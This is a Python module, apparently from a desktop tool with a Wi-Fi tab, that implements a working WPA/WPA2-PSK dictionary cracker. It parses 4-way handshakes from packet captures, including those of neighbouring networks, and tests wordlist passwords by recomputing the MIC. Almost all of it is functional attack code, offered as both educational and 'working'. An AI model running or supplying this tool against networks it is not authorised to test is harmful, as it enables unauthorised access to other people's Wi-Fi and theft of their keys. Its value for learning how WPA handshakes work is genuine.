"""
WPA2-PSK handshake dictionary cracker (educational + working).

Authorized / educational use ONLY, against your own hotspot.

What it does:
  1. Pull the 4-way handshake out of a capture (ANonce, SNonce, the two MACs,
     the captured MIC, and the raw EAPOL message-2 bytes).
  2. For each password in a wordlist:
         PMK  = PBKDF2-HMAC-SHA1(password, SSID, 4096)          # password -> master key
         PTK  = PRF-512(PMK, "Pairwise key expansion", nonces+macs)
         KCK  = first 16 bytes of PTK
         MIC' = HMAC-SHA1(KCK, EAPOL_msg2_with_MIC_zeroed)[:16]
     If MIC' == captured MIC  ->  that password is the Wi-Fi key.

This is the same algorithm aircrack-ng/hashcat use; it's intentionally readable,
not fast. Use it to understand and to crack small/targeted lists.

This module is pure logic (scapy + hashlib/hmac). The UI (ui/tab_wifi.py)
drives it: load a capture, pick a network, pick a wordlist, and call
`crack()` on a background thread with progress callbacks.
"""
import hmac
import hashlib
import time

# scapy is only needed to READ capture files. Import it softly so a missing
# scapy can never kill app startup (this module is imported eagerly via the
# Wi-Fi tab) -- the requirement is enforced at call time instead, where the UI
# catches it and shows a friendly message. The crypto path (password_matches /
# crack) uses only hashlib/hmac and works with or without scapy.
try:
    from scapy.all import rdpcap, Dot11, Dot11Beacon, Dot11Elt, EAPOL
    _SCAPY_OK = True
except Exception:   # ImportError, or a broken scapy in a frozen bundle
    rdpcap = Dot11 = Dot11Beacon = Dot11Elt = EAPOL = None
    _SCAPY_OK = False


def _require_scapy():
    if not _SCAPY_OK:
        raise RuntimeError(
            "scapy is required to read capture files. Install it with: pip install scapy")


# ---- the three crypto steps -------------------------------------------------

def pmk_from_password(password: str, ssid: str) -> bytes:
    """Step 1: password -> 32-byte master key (the slow 4096-round blender)."""
    return hashlib.pbkdf2_hmac("sha1", password.encode(), ssid.encode(), 4096, 32)


def prf512(pmk: bytes, label: bytes, data: bytes) -> bytes:
    """Step 2 helper: stretch to 64 bytes with repeated HMAC-SHA1."""
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]


def mic_for_password(password, ssid, ap_mac, cl_mac, anonce, snonce, eapol_m2, key_ver):
    """Steps 1-3: password -> candidate MIC for this handshake."""
    pmk = pmk_from_password(password, ssid)
    # B = min(mac)+max(mac)+min(nonce)+max(nonce)  (the 802.11 ordering rule)
    b = (min(ap_mac, cl_mac) + max(ap_mac, cl_mac)
         + min(anonce, snonce) + max(anonce, snonce))
    ptk = prf512(pmk, b"Pairwise key expansion", b)
    kck = ptk[:16]                          # Key Confirmation Key
    if key_ver == 1:                        # WPA/TKIP uses MD5
        return hmac.new(kck, eapol_m2, hashlib.md5).digest()[:16]
    return hmac.new(kck, eapol_m2, hashlib.sha1).digest()[:16]   # WPA2 uses SHA1


def candidate_mic(password, hs):
    """Compute this password's MIC for a handshake dict (from extract_handshake)."""
    return mic_for_password(password, hs["ssid"], hs["ap_mac"], hs["cl_mac"],
                            hs["anonce"], hs["snonce"], hs["eapol_m2"], hs["key_ver"])


def password_matches(password, hs):
    """True if this password reproduces the captured MIC -> it's the Wi-Fi key."""
    return candidate_mic(password, hs) == hs["mic"]


# ---- pull the handshake out of the capture ----------------------------------

def _eapol_bytes(pkt):
    """Full 802.1X/EAPOL frame bytes, trimmed to its own length (drops FCS)."""
    raw = bytes(pkt[EAPOL])
    length = int.from_bytes(raw[2:4], "big")   # EAPOL header length field
    return raw[:4 + length]


def _parse_key(raw):
    """Slice the EAPOL-Key fields out of the raw frame (offsets fixed by 802.11)."""
    key_info = int.from_bytes(raw[5:7], "big")
    replay = int.from_bytes(raw[9:17], "big")
    nonce = raw[17:49]
    mic = raw[81:97]
    return key_info, replay, nonce, mic


def _ssid_map(pkts):
    """map BSSID -> SSID from beacons/probe responses"""
    ssids = {}
    for p in pkts:
        if p.haslayer(Dot11Beacon) and p.haslayer(Dot11Elt):
            bssid = p[Dot11].addr3
            elt = p.getlayer(Dot11Elt)
            while elt:
                if elt.ID == 0 and elt.info:
                    try:
                        ssids.setdefault(bssid, elt.info.decode(errors="replace"))
                    except Exception:
                        pass
                    break
                elt = elt.payload.getlayer(Dot11Elt)
    return ssids


def _collect_handshakes(pkts, ssids):
    """Return {bssid: handshake dict} for every complete 4-way handshake in the capture.

    A capture of the air holds our own hotspot AND the neighbours', so there can be
    several. We keep the first complete handshake per BSSID.
    """
    # collect ALL message-1s (ANonce, from AP) and message-2s (SNonce+MIC, from
    # client). We keep every one and pair them by replay counter, because a
    # capture often also holds message 4 (which looks like M2 but has a zero
    # nonce + the Secure bit) and retransmissions.
    m1s, m2s = [], []
    for p in pkts:
        if not p.haslayer(EAPOL) or not p.haslayer(Dot11):
            continue
        raw = _eapol_bytes(p)
        if len(raw) < 97:
            continue
        key_info, replay, nonce, mic = _parse_key(raw)
        has_mic = bool(key_info & 0x0100)
        has_ack = bool(key_info & 0x0080)
        install = bool(key_info & 0x0040)
        secure = bool(key_info & 0x0200)
        nonce_zero = (nonce == b"\x00" * 32)
        bssid = p[Dot11].addr3
        a1, a2 = p[Dot11].addr1, p[Dot11].addr2
        if has_ack and not has_mic:                 # message 1: AP -> client
            m1s.append({"bssid": bssid, "replay": replay, "anonce": nonce,
                        "ap": a2, "cl": a1})
        elif has_mic and not has_ack and not install and not secure and not nonce_zero:
            # message 2 only (NOT message 4: that has a zero nonce + Secure bit)
            zeroed = raw[:81] + b"\x00" * 16 + raw[97:]
            m2s.append({"bssid": bssid, "replay": replay, "snonce": nonce,
                        "mic": mic, "eapol": zeroed, "ap": a1, "cl": a2,
                        "ver": key_info & 0x0007})

    def mac_bytes(macstr):
        return bytes(int(x, 16) for x in macstr.split(":"))

    # pair an M2 with the M1 that shares its BSSID, client, and replay counter
    found = {}
    for m2 in m2s:
        if not m2["bssid"] or m2["bssid"] in found:
            continue
        for m1 in m1s:
            if (m1["bssid"] == m2["bssid"] and m1["cl"] == m2["cl"]
                    and m1["replay"] == m2["replay"]):
                ssid = ssids.get(m2["bssid"])
                if not ssid:
                    continue
                found[m2["bssid"]] = {
                    "bssid": m2["bssid"],
                    "ssid": ssid,
                    "ap_mac": mac_bytes(m2["ap"]),
                    "cl_mac": mac_bytes(m2["cl"]),
                    "anonce": m1["anonce"],
                    "snonce": m2["snonce"],
                    "mic": m2["mic"],
                    "eapol_m2": m2["eapol"],
                    "key_ver": m2["ver"],
                }
                break
    return found


def all_handshakes(pcap_path):
    """Every complete handshake in the capture, as a list (one per network)."""
    _require_scapy()
    pkts = rdpcap(pcap_path)
    return list(_collect_handshakes(pkts, _ssid_map(pkts)).values())


def extract_handshake(pcap_path, want_bssid=None, want_ssid=None):
    """One handshake: the one matching want_bssid/want_ssid, else the first found."""
    _require_scapy()
    pkts = rdpcap(pcap_path)
    hss = _collect_handshakes(pkts, _ssid_map(pkts))
    for hs in hss.values():
        if want_bssid and hs["bssid"].lower() != want_bssid.lower():
            continue
        if want_ssid and hs["ssid"] != want_ssid:
            continue
        return hs
    return None


# ---- dictionary attack driver (used by ui/tab_wifi.py) ---------------------

def crack(handshake, wordlist_path, progress_cb=None, should_stop=None):
    """Try each password in wordlist_path against a handshake dict (from all_handshakes/
    extract_handshake). WPA rules: skip passwords shorter than 8 or longer than 63.
    progress_cb(tried:int, speed:float, last:str) fires every 200 candidates.
    should_stop() -> bool lets the caller cancel.
    Returns {"found": bool, "password": str|None, "tried": int, "stopped": bool}."""
    tried = 0
    start = time.monotonic()
    found = None
    stopped = False
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            if should_stop is not None and should_stop():
                stopped = True
                break
            pw = line.rstrip("\r\n")
            if len(pw) < 8 or len(pw) > 63:   # WPA password length rules
                continue
            tried += 1
            if password_matches(pw, handshake):
                found = pw
                break
            if progress_cb is not None and tried % 200 == 0:
                dt = max(time.monotonic() - start, 1e-6)
                progress_cb(tried, round(tried / dt, 1), pw)

    return {
        "found": found is not None,
        "password": found,
        "tried": tried,
        "stopped": stopped,
    }
